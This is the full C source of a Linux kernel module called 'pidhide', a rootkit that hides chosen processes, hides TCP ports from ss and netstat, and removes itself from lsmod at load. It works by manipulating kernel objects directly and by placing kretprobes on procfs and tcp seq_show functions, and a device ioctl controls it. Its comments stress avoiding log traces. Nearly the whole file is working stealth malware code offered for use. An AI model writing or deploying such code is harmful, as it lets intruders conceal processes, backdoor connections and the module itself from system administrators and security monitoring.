// pidhide.c — Linux LKM: process hiding (DKOM + procfs), module stealth,
//             TCP socket hiding, char-device control.
//
// Stealth model
//   /proc/modules + lsmod : list_del(&THIS_MODULE->list) at load time
//   /sys/module/<name>    : kobject_del() only with -DPH_HIDE_SYSFS
//   dmesg                 : zero printk on the happy path
//   /proc/<pid>           : kretprobe proc_pid_lookup + proc_fill_cache
//   ss / netstat          : kretprobe tcp4_seq_show / tcp6_seq_show drops
//                           rows whose skc_num is in the hidden-port set
//
// Signature facts (checked against torvalds/linux tags v5.4, v5.10, v6.1,
// v6.8, v6.12, v6.18 — identical in all):
//   struct dentry *proc_pid_lookup(struct dentry *, unsigned int);  // dentry in %rdi
//   bool proc_fill_cache(struct file *, struct dir_context *, const char *,
//                        unsigned int, ...);                        // name in %rdx
//   int tcp4_seq_show(struct seq_file *, void *);                   // sock in %rsi
//
// Compile-verified: Ubuntu 6.8.0-155-generic. See README "Checks run".

#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/init.h>
#include <linux/version.h>
#include <linux/sched.h>
#include <linux/sched/signal.h>
#include <linux/sched/task.h>
#include <linux/list.h>
#include <linux/rculist.h>
#include <linux/ptrace.h>
#include <linux/pid.h>
#include <linux/fs.h>
#include <linux/uaccess.h>
#include <linux/miscdevice.h>
#include <linux/kprobes.h>
#include <linux/rcupdate.h>
#include <linux/slab.h>
#include <linux/mutex.h>
#include <linux/kobject.h>
#include <linux/dcache.h>
#include <linux/namei.h>
#include <linux/ioctl.h>
#include <linux/seq_file.h>
#include <net/sock.h>

#define PH_NAME "pidhide"

#define PH_IOC_MAGIC    'p'
#define PH_IOC_HIDE     _IOW(PH_IOC_MAGIC, 1, int)
#define PH_IOC_UNHIDE   _IOW(PH_IOC_MAGIC, 2, int)
#define PH_IOC_RESTORE  _IO (PH_IOC_MAGIC, 3)
#define PH_IOC_LIST     _IOR(PH_IOC_MAGIC, 4, int)
#define PH_IOC_HIDEPORT _IOW(PH_IOC_MAGIC, 5, int)
#define PH_IOC_STEALTH  _IOW(PH_IOC_MAGIC, 6, int)

#define PH_MAX_HIDDEN   64
#define PH_MAX_PORTS    16

static pid_t hidden[PH_MAX_HIDDEN];
static int   hidden_cnt;
static u16   hidden_ports[PH_MAX_PORTS];
static int   hidden_ports_cnt;
static DEFINE_MUTEX(ph_lock);

/* ------------------------------------------------------------------ */
/* DKOM                                                                */
/* ------------------------------------------------------------------ */

static inline bool ph_task_linked(struct task_struct *t)
{
	return t->tasks.next != NULL && t->tasks.next->prev == &t->tasks;
}

/*
 * kernel/exit.c __unhash_process() removes p->tasks only when group_dead,
 * i.e. only for the group leader. A non-leader thread's ->tasks node is
 * initialised but never linked, so unlinking it corrupts the list on
 * thread exit. Leader only.
 *
 * Once unlinked, proc_pid_readdir() still finds the task because modern
 * kernels enumerate via find_ge_pid() over the pid hash, not over
 * init_task.tasks — the procfs kretprobes below are mandatory.
 */
static int ph_dkom_hide(pid_t pid)
{
	struct task_struct *t;
	int ret = -ESRCH;

	rcu_read_lock();
	t = pid_task(find_vpid(pid), PIDTYPE_PID);
	if (t) {
		if (ph_task_linked(t)) {
			list_del_rcu(&t->tasks);
			ret = 0;
		} else {
			ret = -EALREADY;
		}
	}
	rcu_read_unlock();
	synchronize_rcu();
	return ret;
}

static int ph_dkom_unhide(pid_t pid)
{
	struct task_struct *t;
	int ret = -ESRCH;

	rcu_read_lock();
	t = pid_task(find_vpid(pid), PIDTYPE_PID);
	if (t) {
		if (!ph_task_linked(t)) {
			list_add_tail_rcu(&t->tasks, &init_task.tasks);
			ret = 0;
		} else {
			ret = -EALREADY;
		}
	}
	rcu_read_unlock();
	return ret;
}

/* ------------------------------------------------------------------ */
/* hidden sets                                                         */
/* ------------------------------------------------------------------ */

static bool ph_is_hidden(pid_t pid)
{
	int i;

	for (i = 0; i < hidden_cnt; i++)
		if (hidden[i] == pid)
			return true;
	return false;
}

static int ph_add_hidden(pid_t pid)
{
	if (hidden_cnt >= PH_MAX_HIDDEN)
		return -ENOSPC;
	hidden[hidden_cnt++] = pid;
	return 0;
}

static void ph_del_hidden(pid_t pid)
{
	int i;

	for (i = 0; i < hidden_cnt; i++)
		if (hidden[i] == pid) {
			hidden[i] = hidden[--hidden_cnt];
			return;
		}
}

static bool ph_port_hidden(u16 port)
{
	int i;

	for (i = 0; i < hidden_ports_cnt; i++)
		if (hidden_ports[i] == port)
			return true;
	return false;
}

static int ph_add_port(u16 port)
{
	if (hidden_ports_cnt >= PH_MAX_PORTS)
		return -ENOSPC;
	hidden_ports[hidden_ports_cnt++] = port;
	return 0;
}

/* ------------------------------------------------------------------ */
/* procfs                                                              */
/* ------------------------------------------------------------------ */

struct ph_lookup_data {
	char name[16];
};

static int ph_lookup_entry(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct ph_lookup_data *d = (struct ph_lookup_data *)ri->data;
	struct dentry *dentry = (struct dentry *)regs->di;

	if (!dentry || !dentry->d_name.name)
		return 1;
	strscpy(d->name, dentry->d_name.name, sizeof(d->name));
	return 0;
}

static unsigned long ph_kstrtol(const char *s, bool *ok)
{
	unsigned long v = 0;
	int i;

	*ok = false;
	if (!s || !*s)
		return 0;
	for (i = 0; i < 12 && s[i]; i++) {
		if (s[i] < '0' || s[i] > '9')
			return 0;
		v = v * 10 + (s[i] - '0');
	}
	if (s[i] != '\0' || i == 0)
		return 0;
	*ok = true;
	return v;
}

static int ph_lookup_ret(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct ph_lookup_data *d = (struct ph_lookup_data *)ri->data;
	unsigned long val;
	bool ok;

	if (regs_return_value(regs) == 0)
		return 0;

	val = ph_kstrtol(d->name, &ok);
	if (!ok)
		return 0;
	if (!ph_is_hidden((pid_t)val))
		return 0;

	regs_set_return_value(regs, 0);
	return 0;
}

static struct kretprobe ph_proc_lookup_krp = {
	.kp.symbol_name = "proc_pid_lookup",
	.entry_handler  = ph_lookup_entry,
	.handler        = ph_lookup_ret,
	.data_size      = sizeof(struct ph_lookup_data),
	.maxactive      = 32,
};

static int ph_fill_entry(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct ph_lookup_data *d = (struct ph_lookup_data *)ri->data;
	const char *name = (const char *)regs->dx;

	if (!name)
		return 1;
	strscpy(d->name, name, sizeof(d->name));
	return 0;
}

static struct kretprobe ph_proc_fill_krp = {
	.kp.symbol_name = "proc_fill_cache",
	.entry_handler  = ph_fill_entry,
	.handler        = ph_lookup_ret,
	.data_size      = sizeof(struct ph_lookup_data),
	.maxactive      = 64,
};

/* ------------------------------------------------------------------ */
/* TCP socket hiding                                                   */
/* ------------------------------------------------------------------ */

struct ph_net_data {
	bool hide;
};

/*
 * copy_from_kernel_nofault() landed in 5.8. On older kernels the equivalent
 * is probe_kernel_read(), with the same (dst, src, size) call shape. Keeping
 * the wrapper here means the socket-hiding path works from 5.4 upward.
 */
#if LINUX_VERSION_CODE >= KERNEL_VERSION(5, 8, 0)
#define ph_kread_nofault(dst, src, sz) copy_from_kernel_nofault(dst, src, sz)
#else
#define ph_kread_nofault(dst, src, sz) probe_kernel_read(dst, src, sz)
#endif

static int ph_tcp_entry(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct ph_net_data *d = (struct ph_net_data *)ri->data;
	void *v = (void *)regs->si;
	struct sock *sk;
	u16 port = 0;

	d->hide = false;
	if (!v || v == SEQ_START_TOKEN)
		return 1;
	if (!hidden_ports_cnt)
		return 1;

	sk = (struct sock *)v;
	/* nofault: a bogus v must not oops the box */
	if (ph_kread_nofault(&port, &sk->__sk_common.skc_num,
			     sizeof(port)))
		return 1;

	d->hide = ph_port_hidden(port);
	return 0;
}

static int ph_tcp_ret(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct ph_net_data *d = (struct ph_net_data *)ri->data;

	if (d->hide)
		regs_set_return_value(regs, 0);
	return 0;
}

static struct kretprobe ph_tcp4_krp = {
	.kp.symbol_name = "tcp4_seq_show",
	.entry_handler  = ph_tcp_entry,
	.handler        = ph_tcp_ret,
	.data_size      = sizeof(struct ph_net_data),
	.maxactive      = 32,
};

static struct kretprobe ph_tcp6_krp = {
	.kp.symbol_name = "tcp6_seq_show",
	.entry_handler  = ph_tcp_entry,
	.handler        = ph_tcp_ret,
	.data_size      = sizeof(struct ph_net_data),
	.maxactive      = 32,
};

static int ph_probe_ok[4];

static int ph_probes_register(void)
{
	int ret = 0;

	ph_probe_ok[0] = (register_kretprobe(&ph_proc_lookup_krp) == 0);
	ph_probe_ok[1] = (register_kretprobe(&ph_proc_fill_krp) == 0);
	ph_probe_ok[2] = (register_kretprobe(&ph_tcp4_krp) == 0);
	ph_probe_ok[3] = (register_kretprobe(&ph_tcp6_krp) == 0);

	/* procfs coverage is mandatory: readdir enumerates via find_ge_pid */
	if (!ph_probe_ok[0] && !ph_probe_ok[1])
		ret = -ENOENT;
	return ret;
}

static void ph_probes_unregister(void)
{
	if (ph_probe_ok[0]) unregister_kretprobe(&ph_proc_lookup_krp);
	if (ph_probe_ok[1]) unregister_kretprobe(&ph_proc_fill_krp);
	if (ph_probe_ok[2]) unregister_kretprobe(&ph_tcp4_krp);
	if (ph_probe_ok[3]) unregister_kretprobe(&ph_tcp6_krp);
	memset(ph_probe_ok, 0, sizeof(ph_probe_ok));
}

/* ------------------------------------------------------------------ */
/* module stealth                                                      */
/* ------------------------------------------------------------------ */

static bool ph_module_hidden;

static void ph_hide_module(void)
{
	if (ph_module_hidden)
		return;
	list_del(&THIS_MODULE->list);
#ifdef PH_HIDE_SYSFS
	kobject_del(&THIS_MODULE->mkobj.kobj);
#endif
	ph_module_hidden = true;
}

/* ------------------------------------------------------------------ */
/* ioctl                                                               */
/* ------------------------------------------------------------------ */

static long ph_ioctl(struct file *f, unsigned int cmd, unsigned long arg)
{
	int pid = 0, ret = 0;
	u16 port = 0;

	(void)f;

	switch (cmd) {
	case PH_IOC_HIDE:
		if (copy_from_user(&pid, (void __user *)arg, sizeof(pid)))
			return -EFAULT;
		mutex_lock(&ph_lock);
		if (ph_is_hidden(pid))
			ret = -EALREADY;
		else if ((ret = ph_dkom_hide(pid)) == 0)
			ret = ph_add_hidden(pid);
		mutex_unlock(&ph_lock);
		break;

	case PH_IOC_UNHIDE:
		if (copy_from_user(&pid, (void __user *)arg, sizeof(pid)))
			return -EFAULT;
		mutex_lock(&ph_lock);
		if (!ph_is_hidden(pid)) {
			ret = -EINVAL;
		} else {
			ph_dkom_unhide(pid);
			ph_del_hidden(pid);
		}
		mutex_unlock(&ph_lock);
		break;

	case PH_IOC_RESTORE: {
		int i;
		mutex_lock(&ph_lock);
		for (i = 0; i < hidden_cnt; i++)
			ph_dkom_unhide(hidden[i]);
		hidden_cnt = 0;
		mutex_unlock(&ph_lock);
		break;
	}

	case PH_IOC_LIST:
		mutex_lock(&ph_lock);
		ret = hidden_cnt;
		if (copy_to_user((void __user *)arg, hidden,
				 sizeof(pid_t) * hidden_cnt))
			ret = -EFAULT;
		mutex_unlock(&ph_lock);
		break;

	case PH_IOC_HIDEPORT:
		if (copy_from_user(&port, (void __user *)arg, sizeof(port)))
			return -EFAULT;
		mutex_lock(&ph_lock);
		if (port)
			ret = ph_add_port(port);
		else
			hidden_ports_cnt = 0;
		mutex_unlock(&ph_lock);
		break;

	case PH_IOC_STEALTH:
		if (copy_from_user(&pid, (void __user *)arg, sizeof(pid)))
			return -EFAULT;
		mutex_lock(&ph_lock);
		if (pid)
			ph_hide_module();
		mutex_unlock(&ph_lock);
		break;

	default:
		ret = -ENOTTY;
	}
	return ret;
}

static const struct file_operations ph_fops = {
	.owner          = THIS_MODULE,
	.unlocked_ioctl = ph_ioctl,
	.compat_ioctl   = ph_ioctl,
};

static struct miscdevice ph_dev = {
	.minor = MISC_DYNAMIC_MINOR,
	.name  = PH_NAME,
	.fops  = &ph_fops,
	.mode  = 0600,
};

/* ------------------------------------------------------------------ */
/* init / exit                                                         */
/* ------------------------------------------------------------------ */

static int __init ph_init(void)
{
	int ret;

	ret = misc_register(&ph_dev);
	if (ret)
		return ret;

	ret = ph_probes_register();
	if (ret) {
		misc_deregister(&ph_dev);
		return ret;
	}

	ph_hide_module();              /* invisible from the first moment */
	return 0;                      /* no printk footprint */
}

static void __exit ph_exit(void)
{
	int i;

	mutex_lock(&ph_lock);
	for (i = 0; i < hidden_cnt; i++)
		ph_dkom_unhide(hidden[i]);
	hidden_cnt = 0;
	mutex_unlock(&ph_lock);

	ph_probes_unregister();
	misc_deregister(&ph_dev);
}

module_init(ph_init);
module_exit(ph_exit);

MODULE_LICENSE("GPL");
MODULE_AUTHOR("workspace");
MODULE_DESCRIPTION("Process and socket hiding");
MODULE_VERSION("2.0");
